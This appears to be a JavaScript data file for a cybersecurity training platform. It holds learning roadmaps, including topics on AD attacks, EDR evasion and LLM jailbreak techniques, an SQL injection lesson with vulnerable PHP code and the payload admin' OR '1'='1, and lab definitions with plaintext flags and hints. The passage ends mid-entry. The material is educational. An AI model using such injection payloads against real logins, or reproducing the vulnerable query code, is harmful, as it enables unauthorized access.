// SecureAxis Cybersecurity Learning Platform Data Store

const ROADMAPS_DATA = {
  "ethical-hacking": {
    title: "Ethical Hacking Roadmap",
    description: "Learn how to think like a hacker, discover vulnerabilities, and secure applications.",
    phases: [
      { name: "Beginner", checkpoints: [{ title: "Introduction to Hacking & Ethics", desc: "Understanding scopes, authorization, and legal boundaries." }, { title: "Linux Command Line Basics", desc: "Master navigation, file operations, permissions, and bash scripts." }, { title: "Networking Fundamentals", desc: "Understand TCP/IP, OSI model, subnetting, and protocol analysis." }] },
      { name: "Intermediate", checkpoints: [{ title: "Information Gathering & OSINT", desc: "Passive and active reconnaissance techniques." }, { title: "Vulnerability Scanning", desc: "Using Nmap, Nessus, and analyzing scan reports." }, { title: "System Hacking & Exploitation", desc: "Exploiting system services and basic payload delivery." }] },
      { name: "Advanced", checkpoints: [{ title: "Post-Exploitation Tactics", desc: "Privilege escalation, persistence, and pivoting." }, { title: "Active Directory Hacking", desc: "Kerberoasting, LLMNR poisoning, and pass-the-hash." }, { title: "Wireless Network Security", desc: "WPA2/WPA3 cracking and rogue access points." }] },
      { name: "Expert", checkpoints: [{ title: "Exploit Development", desc: "Buffer overflows, shellcode crafting, and stack protections." }, { title: "Evasion Techniques", desc: "Antivirus, EDR, and firewall bypass methodologies." }, { title: "Red Team Methodologies", desc: "Command & Control (C2) frameworks and physical penetration testing." }] }
    ]
  },
  "penetration-testing": {
    title: "Penetration Testing Roadmap",
    description: "Rigorous training to conduct professional penetration tests and write reports.",
    phases: [
      { name: "Beginner", checkpoints: [{ title: "PTES Standard Overview", desc: "Understanding the Penetration Testing Execution Standard." }, { title: "Basic Scripting (Python & Bash)", desc: "Automate basic tasks and reconnaissance scripts." }] },
      { name: "Intermediate", checkpoints: [{ title: "Web Application Pentesting", desc: "OWASP Top 10 vulnerabilities scanning and manual verification." }, { title: "Network Pentesting", desc: "Attacking firewalls, routers, and internal services." }] },
      { name: "Advanced", checkpoints: [{ title: "Buffer Overflows", desc: "Understanding memory corruption and custom stack overflows." }, { title: "Advanced AD Infrastructure", desc: "Domain takeover, AD trusts exploitation, and Golden Ticket attacks." }] },
      { name: "Expert", checkpoints: [{ title: "Custom Payload Design", desc: "Bypassing modern Windows Defender and SentinelOne." }, { title: "Advanced Reporting & Presentation", desc: "Translating technical vulnerabilities into business risks." }] }
    ]
  },
  "web-security": {
    title: "Web Security Roadmap",
    description: "Deep dive into web architectures, vulnerability hunting, and defense mechanisms.",
    phases: [
      { name: "Beginner", checkpoints: [{ title: "How Web Works", desc: "HTTP request/response lifecycle, cookies, and CORS." }, { title: "Intro to OWASP Top 10", desc: "Brief survey of Injection, XSS, and Broken Auth." }] },
      { name: "Intermediate", checkpoints: [{ title: "SQL Injection & Cross-Site Scripting", desc: "Manual exploitation and database extraction." }, { title: "Authentication & Session Management", desc: "Session hijacking, JWT manipulation, and OAuth flaws." }] },
      { name: "Advanced", checkpoints: [{ title: "Server-Side Request Forgery (SSRF)", desc: "Bypassing firewalls and accessing metadata endpoints." }, { title: "XML External Entity (XXE)", desc: "File extraction and SSRF via XML parsers." }] },
      { name: "Expert", checkpoints: [{ title: "Deserialization Vulnerabilities", desc: "Object injection in PHP, Java, and Python environments." }, { title: "Web Cryptography & Race Conditions", desc: "Breaking JWT signatures and multi-request exploits." }] }
    ]
  },
  "api-security": {
    title: "API Security Roadmap",
    description: "Analyze and secure REST, GraphQL, and gRPC backend endpoints.",
    phases: [
      { name: "Beginner", checkpoints: [{ title: "API Architectures", desc: "Understanding JSON, XML, REST, and HTTP verbs." }, { title: "API Authentication Basics", desc: "API Keys, Basic Auth, and Bearer Tokens." }] },
      { name: "Intermediate", checkpoints: [{ title: "OWASP API Top 10", desc: "BOLA, BFLA, and Mass Assignment flaws." }, { title: "API Recon & Fuzzing", desc: "Using Postman and Gobuster for endpoint enumeration." }] },
      { name: "Advanced", checkpoints: [{ title: "JWT Exploitation", desc: "Algorithm confusion, header injection, and blank signature flaws." }, { title: "Rate Limiting & DoS Bypass", desc: "Identifying missing rate controls and header manipulation." }] },
      { name: "Expert", checkpoints: [{ title: "GraphQL Injection & Introspection", desc: "Exploiting queries, mutations, and subverting schemas." }, { title: "gRPC Reverse Engineering", desc: "Protobuf definitions parsing and endpoint fuzzing." }] }
    ]
  },
  "mobile-security": {
    title: "Mobile Security Roadmap",
    description: "Pentest iOS and Android mobile apps for local leaks and protocol vulnerabilities.",
    phases: [
      { name: "Beginner", checkpoints: [{ title: "Android/iOS Architecture", desc: "Understanding APK, IPA structures and sandboxes." }, { title: "Static Analysis Basics", desc: "Decompiling apps using Jadx and MobSF." }] },
      { name: "Intermediate", checkpoints: [{ title: "Dynamic Analysis Setup", desc: "Interacting with applications via Genymotion and Xcode simulator." }, { title: "Intercepting Mobile Traffic", desc: "Configuring Burp Suite proxy and custom SSL certificates." }] },
      { name: "Advanced", checkpoints: [{ title: "SSL Pinning Bypass", desc: "Writing custom Frida hooks and Objection scripts." }, { title: "Insecure Local Storage", desc: "Analyzing SQLite, shared preferences, and keychain leaks." }] },
      { name: "Expert", checkpoints: [{ title: "Reverse Engineering Apps", desc: "Disassembling native code binaries using Ghidra or IDA." }, { title: "Biometric Bypass Exploit", desc: "Intercepting authentications and subverting biometric hooks." }] }
    ]
  },
  "active-directory": {
    title: "Active Directory Security Roadmap",
    description: "Master Windows domain environments, directory databases, and trusts.",
    phases: [
      { name: "Beginner", checkpoints: [{ title: "Windows Server Core", desc: "Installing domain controllers, DNS, and GPOs." }, { title: "AD Concepts", desc: "Domains, Forests, OUs, Groups, and LDAP queries." }] },
      { name: "Intermediate", checkpoints: [{ title: "Local Recon & BloodHound", desc: "Mapping active directory relationships with SharpHound." }, { title: "LLMNR/NBT-NS Poisoning", desc: "Intercepting local hash exchanges using Responder." }] },
      { name: "Advanced", checkpoints: [{ title: "Kerberos Attacks", desc: "Performing Kerberoasting, AS-REP Roasting, and Pass-the-Hash." }, { title: "ACL & GPO Exploitation", desc: "Abusing GenericAll, WriteDacl, and GPO pushes." }] },
      { name: "Expert", checkpoints: [{ title: "AD Forest Takeovers", desc: "Exploiting forest trusts and forging Golden/Silver Tickets." }, { title: "Active Directory Certificate Services", desc: "Abusing ADCS templates (ESC1 - ESC8)." }] }
    ]
  },
  "red-team": {
    title: "Red Team Roadmap",
    description: "Emulate advanced adversaries to challenge enterprise security defenses.",
    phases: [
      { name: "Beginner", checkpoints: [{ title: "Red Team Operations Info", desc: "Understanding scopes, TTPs, and MITRE ATT&CK." }, { title: "Operational Security (OPSEC)", desc: "Basics of hiding indicator patterns." }] },
      { name: "Intermediate", checkpoints: [{ title: "C2 Framework Setup", desc: "Deploying and configuring Havoc, Covenant, or Cobalt Strike." }, { title: "Initial Access Vectors", desc: "Phishing, macros, LNK payloads, and macro bypasses." }] },
      { name: "Advanced", checkpoints: [{ title: "Evasion & Process Injection", desc: "Process hollowing, DLL side-loading, and API unhooking." }, { title: "Lateral Movement", desc: "Executing commands via WinRM, WMI, and PsExec." }] },
      { name: "Expert", checkpoints: [{ title: "Custom Loader Development", desc: "Writing custom payloads in C/C++ bypassing modern EDRs." }, { title: "Active Defense Subversion", desc: "Disabling ETW, AMSI, and hijacking system calls." }] }
    ]
  },
  "blue-team": {
    title: "Blue Team Roadmap",
    description: "Configure defensive architectures, firewalls, threat hunting, and hardening.",
    phases: [
      { name: "Beginner", checkpoints: [{ title: "Defensive Concepts", desc: "Understanding firewalls, IDS/IPS, SIEM, and endpoint defense." }, { title: "System Hardening", desc: "Configuring security policies and disabling vulnerable protocols." }] },
      { name: "Intermediate", checkpoints: [{ title: "Log Analysis", desc: "Analyzing Windows Event Logs, Syslog, and Apache logs." }, { title: "Network Monitoring", desc: "Analyzing packets using Wireshark and Zeek." }] },
      { name: "Advanced", checkpoints: [{ title: "SIEM Deployment & Rules", desc: "Creating detection alerts inside Splunk and Elastic Search." }, { title: "Threat Hunting", desc: "Developing hypothesis and tracking IOCs using Yara." }] },
      { name: "Expert", checkpoints: [{ title: "Incident Response", desc: "Containing active breaches, memory forensics, and timelines." }, { title: "Active Directory Hardening", desc: "Implementing tier administrative systems and disabling NTLM." }] }
    ]
  },
  "soc-analyst": {
    title: "SOC Analyst Roadmap",
    description: "Monitor real-time infrastructure, perform alert triage, and security operations.",
    phases: [
      { name: "Beginner", checkpoints: [{ title: "SOC Operations Basics", desc: "Role of a SOC Analyst, shift duties, and SLA timelines." }, { title: "IT Security Basics", desc: "TCP/IP ports, protocol usage, and subnetting." }] },
      { name: "Intermediate", checkpoints: [{ title: "Alert Triage", desc: "Differentiating false positives from actual security events." }, { title: "EDR Dashboards", desc: "Navigating Defender for Endpoint and Crowdstrike alerts." }] },
      { name: "Advanced", checkpoints: [{ title: "Phishing Investigation", desc: "Parsing email headers, attachments analysis, and sandboxing URL." }, { title: "Threat Intelligence Integration", desc: "Consuming feeds from AlienVault, VirusTotal, and MISP." }] },
      { name: "Expert", checkpoints: [{ title: "Playbook Development", desc: "Writing automated response playbooks in SOAR tools." }, { title: "Threat Hunting Frameworks", desc: "Proactive analysis of anomalous behavior using Splunk." }] }
    ]
  },
  "malware-analysis": {
    title: "Malware Analysis Roadmap",
    description: "Analyze malicious executables safely using static and dynamic methods.",
    phases: [
      { name: "Beginner", checkpoints: [{ title: "Safe Lab Setup", desc: "Creating isolated VM networks for malware detonation." }, { title: "Basic Static Analysis", desc: "Checking file hashes, imports, and string tables." }] },
      { name: "Intermediate", checkpoints: [{ title: "Basic Dynamic Analysis", desc: "Monitoring process creation, registry edits, and network calls." }, { title: "Code Disassembly", desc: "Reading assembly instructions inside IDA Pro or Ghidra." }] },
      { name: "Advanced", checkpoints: [{ title: "Dynamic Debugging", desc: "Setting breakpoints, examining registers in x64dbg." }, { title: "Analyzing Packed Malware", desc: "Identifying packers (UPX) and unpacking native binaries." }] },
      { name: "Expert", checkpoints: [{ title: "Rootkit Analysis", desc: "Kernel-level analysis, kernel debugging, and driver analysis." }, { title: "Anti-Analysis Bypass", desc: "Circumventing debugger checks, timing checks, and virtualization checks." }] }
    ]
  },
  "reverse-engineering": {
    title: "Reverse Engineering Roadmap",
    description: "Deconstruct binary compilations back to readable source schemas.",
    phases: [
      { name: "Beginner", checkpoints: [{ title: "CPU Architectures", desc: "Understanding x86/x64 instruction sets, registers." }, { title: "Assembly Basics", desc: "MOV, ADD, CMP, JMP, CALL, PUSH, POP, and stack structures." }] },
      { name: "Intermediate", checkpoints: [{ title: "Static Tools (Ghidra)", desc: "Decompiling C binaries to mock code trees." }, { title: "Dynamic Analysis (x64dbg)", desc: "Stepping through loops, patch binaries." }] },
      { name: "Advanced", checkpoints: [{ title: "Reverse C++ structures", desc: "Vtables, classes, structures, and constructors analysis." }, { title: "Cryptographic Reversing", desc: "Identifying custom and standard encryption routines." }] },
      { name: "Expert", checkpoints: [{ title: "Exploiting Binary Protections", desc: "Bypassing ASLR, DEP, and Stack Canaries." }, { title: "Custom Obfuscation Reversing", desc: "Devirtualization, handling VM-based packers." }] }
    ]
  },
  "digital-forensics": {
    title: "Digital Forensics Roadmap",
    description: "Extract artifact registries, image filesystems, and reconstruct incidents.",
    phases: [
      { name: "Beginner", checkpoints: [{ title: "Forensics Foundations", desc: "Chain of custody, write blockers, and storage acquisitions." }, { title: "Autopsy Basics", desc: "Loading filesystem images, index files." }] },
      { name: "Intermediate", checkpoints: [{ title: "OS Artifact Analysis", desc: "Retrieving registry keys, Shimcache, Amcache, and Prefetch." }, { title: "Browser Forensics", desc: "Extracting SQLite history, cookies, cache files." }] },
      { name: "Advanced", checkpoints: [{ title: "Memory Forensics", desc: "Extracting running processes and connection stats with Volatility." }, { title: "Network Forensics", desc: "Reconstructing files from PCAP dumps." }] },
      { name: "Expert", checkpoints: [{ title: "Mobile Device Forensics", desc: "Analyzing Android backups, iOS backups, SQLite databases." }, { title: "Malicious Incident Reconstruction", desc: "Creating timeline arrays across disk, memory, and logs." }] }
    ]
  },
  "bug-bounty": {
    title: "Bug Bounty Hunter Roadmap",
    description: "Develop automated scanning, hunting methodologies, and secure rewards.",
    phases: [
      { name: "Beginner", checkpoints: [{ title: "Introduction to Bug Bounties", desc: "Platforms (HackerOne, Bugcrowd), rules, and guidelines." }, { title: "Web Recon basics", desc: "Subdomain scraping, directories finding." }] },
      { name: "Intermediate", checkpoints: [{ title: "Automated Recon", desc: "Writing custom bash recon scripts with Subfinder, httpx." }, { title: "OWASP Vulnerability checks", desc: "Testing XSS, CSRF, IDOR, and SSRF manually." }] },
      { name: "Advanced", checkpoints: [{ title: "Logical Vulnerabilities", desc: "Business logic errors, race conditions, 2FA bypass." }, { title: "API Endpoint Hunting", desc: "Analyzing JS bundles to extract hidden API routes." }] },
      { name: "Expert", checkpoints: [{ title: "Subdomain Takeovers", desc: "Detecting stale CNAME aliases pointing to cloud buckets." }, { title: "Writing Professional Reports", desc: "Drafting reproducible impact statements." }] }
    ]
  },
  "cloud-security": {
    title: "Cloud Security Roadmap",
    description: "Hardening cloud configurations, IAM policies, and infrastructure.",
    phases: [
      { name: "Beginner", checkpoints: [{ title: "Cloud Architecture Basics", desc: "SaaS, PaaS, IaaS, virtual private clouds, storage buckets." }, { title: "Shared Responsibility Model", desc: "What the provider secures vs the customer." }] },
      { name: "Intermediate", checkpoints: [{ title: "Cloud IAM Hardening", desc: "Principle of least privilege, MFA policies, role-based controls." }, { title: "Network Security in Cloud", desc: "Configuring VPC firewalls, security groups, ACLs." }] },
      { name: "Advanced", checkpoints: [{ title: "Cloud Incident Detection", desc: "Consuming logs from CloudTrail, CloudWatch, GuardDuty." }, { title: "Automated Compliance Scan", desc: "Using Prowler and ScoutSuite for configuration scanning." }] },
      { name: "Expert", checkpoints: [{ title: "Securing Multi-Cloud Environments", desc: "Managing IAM across hybrid systems." }, { title: "DevSecOps Cloud Pipelines", desc: "Integrating SAST/DAST inside CI/CD cloud pipelines." }] }
    ]
  },
  "aws-security": {
    title: "AWS Security Roadmap",
    description: "Configure secure Amazon Web Services, IAM, EKS, SQS, S3.",
    phases: [
      { name: "Beginner", checkpoints: [{ title: "AWS Core Security Services", desc: "AWS IAM, AWS Organizations, VPC security basics." }] },
      { name: "Intermediate", checkpoints: [{ title: "Securing AWS S3 & RDS", desc: "Configuring bucket policies, encryption, RDS access lists." }] },
      { name: "Advanced", checkpoints: [{ title: "AWS Threat Hunting", desc: "Analyzing CloudTrail and VPC Flow logs for intruders." }] },
      { name: "Expert", checkpoints: [{ title: "AWS EKS (Kubernetes) Hardening", desc: "Securing cluster components, namespaces, and pod IAM roles." }] }
    ]
  },
  "azure-security": {
    title: "Microsoft Azure Security Roadmap",
    description: "Secure Azure Active Directory, Key Vaults, and compute nodes.",
    phases: [
      { name: "Beginner", checkpoints: [{ title: "Azure IAM (Entra ID)", desc: "Users, Service Principals, and access assignments." }] },
      { name: "Intermediate", checkpoints: [{ title: "Securing Azure Compute", desc: "Deploying secure VM templates, network security groups (NSGs)." }] },
      { name: "Advanced", checkpoints: [{ title: "Azure Key Vault & Storage", desc: "Secrets storage, SasTokens, and storage access policies." }] },
      { name: "Expert", checkpoints: [{ title: "Azure Security Center / Sentinel", desc: "Setting up log ingestion, threat hunting dashboards." }] }
    ]
  },
  "gcp-security": {
    title: "GCP Security Roadmap",
    description: "Secure Google Cloud Platform projects, service accounts, and networks.",
    phases: [
      { name: "Beginner", checkpoints: [{ title: "GCP Organization Resource Hierarchy", desc: "Folders, Projects, and IAM bindings." }] },
      { name: "Intermediate", checkpoints: [{ title: "GCP Service Accounts Hardening", desc: "Service account keys management, least privilege policies." }] },
      { name: "Advanced", checkpoints: [{ title: "GCP VPC & Cloud Armor", desc: "Custom network routing, configuring WAF rules." }] },
      { name: "Expert", checkpoints: [{ title: "GCP Audit Logs Monitoring", desc: "Analyzing Admin Activity logs and Data Access logs." }] }
    ]
  },
  "devsecops": {
    title: "DevSecOps Roadmap",
    description: "Automate security testing pipelines inside continuous integrations.",
    phases: [
      { name: "Beginner", checkpoints: [{ title: "CI/CD Basics", desc: "Understanding GitHub Actions, GitLab CI pipelines." }] },
      { name: "Intermediate", checkpoints: [{ title: "Integrating SAST Tools", desc: "Using Semgrep, SonarQube inside automated code checks." }] },
      { name: "Advanced", checkpoints: [{ title: "SCA & Secret Scanning", desc: "Detecting vulnerable packages with Snyk, secret leaks with Gitleaks." }] },
      { name: "Expert", checkpoints: [{ title: "Infrastructure as Code (IaC) Scan", desc: "Scanning Terraform, CloudFormation for misconfigs using Checkov." }] }
    ]
  },
  "kubernetes-security": {
    title: "Kubernetes Security Roadmap",
    description: "Harden container orchestrators, Pods, API servers, and nodes.",
    phases: [
      { name: "Beginner", checkpoints: [{ title: "Kubernetes Core Architecture", desc: "Control plane, Kubelet, API Server, etcd, Pods, Services." }] },
      { name: "Intermediate", checkpoints: [{ title: "Kubernetes RBAC", desc: "Configuring Roles, RoleBindings, ClusterRoles securely." }] },
      { name: "Advanced", checkpoints: [{ title: "Network Policies & Network Segments", desc: "Isolating pods traffic using CNI network plugins." }] },
      { name: "Expert", checkpoints: [{ title: "Pod Security Standards (Admission Controllers)", desc: "Restricting pods privilege, executing runtime security with Falco." }] }
    ]
  },
  "linux": {
    title: "Linux Security & Sysadmin Roadmap",
    description: "Configure secure Linux operations, processes, and permissions.",
    phases: [
      { name: "Beginner", checkpoints: [{ title: "Linux Basics", desc: "File commands, file permissions, shell environment." }] },
      { name: "Intermediate", checkpoints: [{ title: "System Administration", desc: "Managing services, cron jobs, network configuration." }] },
      { name: "Advanced", checkpoints: [{ title: "Linux Hardening", desc: "Securing SSH, PAM configurations, auditing logs with Auditd." }] },
      { name: "Expert", checkpoints: [{ title: "Linux Kernel Security", desc: "Configuring AppArmor, SELinux, and sysctl hardening." }] }
    ]
  },
  "networking": {
    title: "Networking Security Roadmap",
    description: "Understand protocols, subnets, routers, firewalls, and PCAP analysis.",
    phases: [
      { name: "Beginner", checkpoints: [{ title: "OSI & TCP/IP Model", desc: "Data encapsulation, IP addressing, DNS, DHCP." }] },
      { name: "Intermediate", checkpoints: [{ title: "Routing & Subnetting", desc: "Configuring VLANs, subnetting IP networks." }] },
      { name: "Advanced", checkpoints: [{ title: "Traffic Analysis", desc: "Analyzing TCP handshakes and DNS queries inside Wireshark." }] },
      { name: "Expert", checkpoints: [{ title: "Intrusion Detection System (IDS)", desc: "Writing detection rules for Snort or Suricata." }] }
    ]
  },
  "python-hackers": {
    title: "Python for Hackers Roadmap",
    description: "Write custom port scanners, exploit payloads, and reverse shells.",
    phases: [
      { name: "Beginner", checkpoints: [{ title: "Python Fundamentals", desc: "Syntax, variables, loops, lists, dictionaries." }] },
      { name: "Intermediate", checkpoints: [{ title: "Socket Programming", desc: "Writing simple TCP client-server chat consoles." }] },
      { name: "Advanced", checkpoints: [{ title: "Scraping & Recon Scripts", desc: "Automating directory brute force using requests library." }] },
      { name: "Expert", checkpoints: [{ title: "Custom Exploit Scripts", desc: "Writing buffer overflow triggers, shellcode injecting scripts." }] }
    ]
  },
  "bash-scripting": {
    title: "Bash Scripting Roadmap",
    description: "Automate terminal sequences, outputs, and system maintenance.",
    phases: [
      { name: "Beginner", checkpoints: [{ title: "Shell Basics", desc: "Writing first scripts, standard inputs/outputs, variables." }] },
      { name: "Intermediate", checkpoints: [{ title: "Control Flow in Bash", desc: "Writing loops, conditional branches, functions." }] },
      { name: "Advanced", checkpoints: [{ title: "Text Parsing", desc: "Using grep, sed, and awk to parse system log files." }] },
      { name: "Expert", checkpoints: [{ title: "Automated Recon Pipelines", desc: "Chaining CLI commands to execute subdomains scans." }] }
    ]
  },
  "powershell": {
    title: "PowerShell for Hackers Roadmap",
    description: "Use PowerShell for internal AD enumeration and post-exploitation.",
    phases: [
      { name: "Beginner", checkpoints: [{ title: "PowerShell Commandlet Basics", desc: "Get-Help, Get-Process, variables, pipe operators." }] },
      { name: "Intermediate", checkpoints: [{ title: "Windows Management Instrumentation", desc: "Querying system hardware and system info via WMI/CIM." }] },
      { name: "Advanced", checkpoints: [{ title: "Active Directory Commandlets", desc: "Enrolling groups, discovering accounts with PowerView." }] },
      { name: "Expert", checkpoints: [{ title: "Memory Injection via PowerShell", desc: "Loading assemblies dynamically, bypassing AMSI." }] }
    ]
  },
  "ai-security": {
    title: "AI & ML Security Roadmap",
    description: "Examine security boundaries of AI pipelines, model poisoning, and attacks.",
    phases: [
      { name: "Beginner", checkpoints: [{ title: "AI/ML Basics", desc: "Supervised vs unsupervised learning, neural network pipelines." }] },
      { name: "Intermediate", checkpoints: [{ title: "Adversarial Machine Learning", desc: "Fuzzing datasets to trigger classification bypass." }] },
      { name: "Advanced", checkpoints: [{ title: "Data Poisoning Attacks", desc: "Corrupting training models dataset resources." }] },
      { name: "Expert", checkpoints: [{ title: "Model Inversion & Exfiltration", desc: "Extracting raw training database elements from weights." }] }
    ]
  },
  "llm-security": {
    title: "LLM Security Roadmap",
    description: "Secure Large Language Models, applications, and agents structures.",
    phases: [
      { name: "Beginner", checkpoints: [{ title: "How LLMs Work", desc: "Tokens, parameters, context windows, API queries." }] },
      { name: "Intermediate", checkpoints: [{ title: "OWASP LLM Top 10", desc: "Prompt injection, insecure output handling, data leaks." }] },
      { name: "Advanced", checkpoints: [{ title: "Indirect Prompt Injection", desc: "Abusing web-crawling agents using hidden web page tokens." }] },
      { name: "Expert", checkpoints: [{ title: "Securing RAG Pipelines", desc: "Validating documents in Vector DBs, input/output filters." }] }
    ]
  },
  "prompt-injection": {
    title: "Prompt Injection Roadmap",
    description: "Understand jailbreaking, data extraction, and agent subversions.",
    phases: [
      { name: "Beginner", checkpoints: [{ title: "Prompt Injection Concepts", desc: "Direct vs indirect injection, jailbreaking boundaries." }] },
      { name: "Intermediate", checkpoints: [{ title: "Jailbreak Techniques", desc: "Roleplay prompts, base64 prompts, translator bypasses." }] },
      { name: "Advanced", checkpoints: [{ title: "Data Exfiltration via LLM", desc: "Forcing agents to leak private system instructions." }] },
      { name: "Expert", checkpoints: [{ title: "Autonomous Agent Poisoning", desc: "Hijacking tool calls and database queries via prompts." }] }
    ]
  },
  "osint": {
    title: "Open Source Intelligence (OSINT) Roadmap",
    description: "Discover public exposures, digital footprints, and open-source intelligence.",
    phases: [
      { name: "Beginner", checkpoints: [{ title: "OSINT Core Framework", desc: "Searching search engines, Google Dorking, caching tools." }] },
      { name: "Intermediate", checkpoints: [{ title: "Domain & DNS Intelligence", desc: "Harvesting emails, checking certificate transparency logs." }] },
      { name: "Advanced", checkpoints: [{ title: "Social Media Intelligence (SOCINT)", desc: "Tracing accounts, analyzing metadata inside uploaded images." }] },
      { name: "Expert", checkpoints: [{ title: "Geolocation & Image Analysis", desc: "Triangulating photos coordinates via visual landmarks." }] }
    ]
  },
  "cryptography": {
    title: "Cryptography Roadmap",
    description: "Analyze symmetric ciphers, public keys, hashes, and RSA/ECC algorithms.",
    phases: [
      { name: "Beginner", checkpoints: [{ title: "Basic Ciphers & Encoding", desc: "Base64, Hex, XOR, Caesar, ROT13 ciphers." }] },
      { name: "Intermediate", checkpoints: [{ title: "Symmetric Cryptography", desc: "Understanding block sizes, AES modes (CBC vs GCM)." }] },
      { name: "Advanced", checkpoints: [{ title: "Asymmetric Cryptography", desc: "Mathematics of RSA, Diffie-Hellman, ECC keys." }] },
      { name: "Expert", checkpoints: [{ title: "Cryptographic Vulnerabilities", desc: "Padding oracle attacks, length extension, weak RSA keys." }] }
    ]
  },
  "ctf-roadmap": {
    title: "CTF Competing Roadmap",
    description: "Optimize solving speed for jeopardy and boot2root matches.",
    phases: [
      { name: "Beginner", checkpoints: [{ title: "CTF Overview", desc: "Categories (Crypto, Web, Rev, Pwn, Forensic) and tools." }] },
      { name: "Intermediate", checkpoints: [{ title: "Command Line Toolkit", desc: "Using pwntools, gdb, cypherchef, john the ripper." }] },
      { name: "Advanced", checkpoints: [{ title: "Exploiting Standard Binaries", desc: "Buffer overflows, format string vulnerabilities." }] },
      { name: "Expert", checkpoints: [{ title: "Fast-Solving Workflows", desc: "Automating flags submissions and solving setups." }] }
    ]
  }
};

const COURSES_DATA = [
  {
    id: "intro-ethical-hacking",
    title: "Introduction to Ethical Hacking",
    description: "Start your cybersecurity journey by learning foundational concepts, terminology, and legal frameworks.",
    difficulty: "Beginner",
    xpReward: 300,
    lessons: [
      {
        id: "eh-lesson-1",
        title: "Introduction & Legal Boundaries",
        videoUrl: "https://www.w3schools.com/html/mov_bbb.mp4",
        content: `
          <h3>What is Ethical Hacking?</h3>
          <p>Ethical hacking involves an authorized attempt to gain unauthorized access to a computer system, application, or data. Unlike malicious hackers, ethical hackers use their skills to improve security rather than compromise it.</p>
          <h3>Types of Hackers:</h3>
          <ul>
            <li><strong>White Hat:</strong> Ethical hackers who operate with explicit permission and seek to secure systems.</li>
            <li><strong>Black Hat:</strong> Malicious actors who hack for personal gain, financial reward, or disruption.</li>
            <li><strong>Grey Hat:</strong> Individuals who may find vulnerabilities without permission but disclose them without malicious intent.</li>
          </ul>
          <h3>Legal & Ethical Guidelines:</h3>
          <p>Always secure written permission (e.g., a Scope of Work or Rules of Engagement) before performing any tests. Hacking without permission is a crime under acts like the Computer Fraud and Abuse Act (CFAA) in the US.</p>
        `,
        flashcards: [
          { front: "What defines a White Hat hacker?", back: "An authorized security professional who acts ethically with permission." },
          { front: "What does CFAA stand for?", back: "Computer Fraud and Abuse Act." }
        ],
        quizzes: [
          {
            question: "Which of the following describes a Grey Hat hacker?",
            options: [
              "Always acts with authorization and aims to protect systems.",
              "Acts maliciously for personal financial gain.",
              "Operates without explicit permission but generally lacks malicious intent.",
              "Only works for government defense agencies."
            ],
            correct: 2,
            explanation: "Grey Hats operate in a grey area—finding flaws without permission, but generally without harmful intentions."
          }
        ]
      },
      {
        id: "eh-lesson-2",
        title: "Reconnaissance Basics",
        videoUrl: "https://www.w3schools.com/html/mov_bbb.mp4",
        content: `
          <h3>Reconnaissance (Information Gathering)</h3>
          <p>Reconnaissance is the first and most critical stage of penetration testing. It involves collecting as much information about the target network or organization as possible.</p>
          <h3>Passive vs. Active Reconnaissance:</h3>
          <ul>
            <li><strong>Passive Recon:</strong> Gathering information without directly interacting with the target system (e.g., Google Dorking, Shodan, WHOIS lookups, DNS records).</li>
            <li><strong>Active Recon:</strong> Interacting directly with the target to discover open ports, services, and OS types (e.g., Port scanning with Nmap, directory bruteforcing).</li>
          </ul>
        `,
        flashcards: [
          { front: "What is the key difference between active and passive recon?", back: "Active recon interacts directly with target systems; passive does not." },
          { front: "Give an example of passive recon.", back: "Searching WHOIS databases or Google Dorking." }
        ],
        quizzes: [
          {
            question: "Which of the following is considered an active reconnaissance technique?",
            options: [
              "Reading public blog posts of employees.",
              "Running an Nmap port scan against the target's IP.",
              "Checking domain registry data on WHOIS.",
              "Searching Shodan for indexed camera feeds."
            ],
            correct: 1,
            explanation: "Port scanning with Nmap sends packets directly to the target system, making it active reconnaissance."
          }
        ]
      }
    ]
  },
  {
    id: "web-vuln-exploit",
    title: "Web Vulnerability Exploitation",
    description: "Learn how to identify and exploit common web vulnerabilities like SQL Injection, XSS, and Command Injection.",
    difficulty: "Intermediate",
    xpReward: 500,
    lessons: [
      {
        id: "web-lesson-1",
        title: "SQL Injection (SQLi) Foundations",
        videoUrl: "https://www.w3schools.com/html/mov_bbb.mp4",
        content: `
          <h3>What is SQL Injection?</h3>
          <p>SQL Injection occurs when untrusted user input is directly concatenated into a database query. This allows an attacker to manipulate the query logic, bypassing authentication, reading sensitive data, or executing administrative commands.</p>
          <h3>Example of Vulnerable Code (PHP/SQL):</h3>
          <pre><code>$username = $_POST['username'];\n$query = \"SELECT * FROM users WHERE username = '$username'\";</code></pre>
          <p>If an attacker inputs <code>admin' OR '1'='1</code>, the query becomes:</p>
          <pre><code>SELECT * FROM users WHERE username = 'admin' OR '1'='1'</code></pre>
          <p>Since <code>'1'='1'</code> is always true, the database returns user records, bypassing credentials.</p>
        `,
        flashcards: [
          { front: "What causes SQL Injection?", back: "Concatenating untrusted user input directly into SQL queries without sanitization or parameterization." },
          { front: "What is the primary defense against SQLi?", back: "Using Prepared Statements (Parameterized Queries)." }
        ],
        quizzes: [
          {
            question: "Which is the most secure method to prevent SQL Injection?",
            options: [
              "Filtering out single quotes (') manually.",
              "Using parameterized queries (prepared statements).",
              "Encrypting the database passwords.",
              "Converting all inputs to uppercase."
            ],
            correct: 1,
            explanation: "Parameterized queries ensure the database driver treats input strictly as data, never as executable code."
          }
        ]
      }
    ]
  }
];

const LABS_DATA = [
  {
    id: "linux-basics-lab",
    title: "Linux File Navigation Lab",
    description: "Practice absolute basics of Linux console navigation. Read a hidden flag inside the directory structure.",
    difficulty: "Beginner",
    xpReward: 100,
    type: "terminal",
    objectives: [
      "Navigate to the /home/agent directory",
      "Find the hidden file containing the flag",
      "Print the content of the flag file"
    ],
    hints: [
      "Use 'ls -la' to see hidden files starting with a dot.",
      "Use 'cd /home/agent' to change directories.",
      "Use 'cat .secret_flag.txt' to print the file contents."
    ],
    flagHash: "SECUREAXIS{L1NUX_M4ST3R_88}",
    initialFiles: {
      "/": { type: "dir", children: ["home", "var", "tmp"] },
      "/home": { type: "dir", children: ["agent"] },
      "/home/agent": { type: "dir", children: [".secret_flag.txt", "readme.txt"] },
      "/home/agent/readme.txt": { type: "file", content: "Welcome to SecureAxis. The secret flag is hidden in this directory." },
      "/home/agent/.secret_flag.txt": { type: "file", content: "SECUREAXIS{L1NUX_M4ST3R_88}" }
    }
  },
  {
    id: "sqli-login-bypass",
    title: "SQLi Authentication Bypass Lab",
    description: "Exploit a vulnerable login form using SQL Injection to bypass authentication and retrieve the administrator flag.",
    difficulty: "Intermediate",
    xpReward: 150,
    type: "sqli",
    objectives: [
      "Analyze the login inputs",
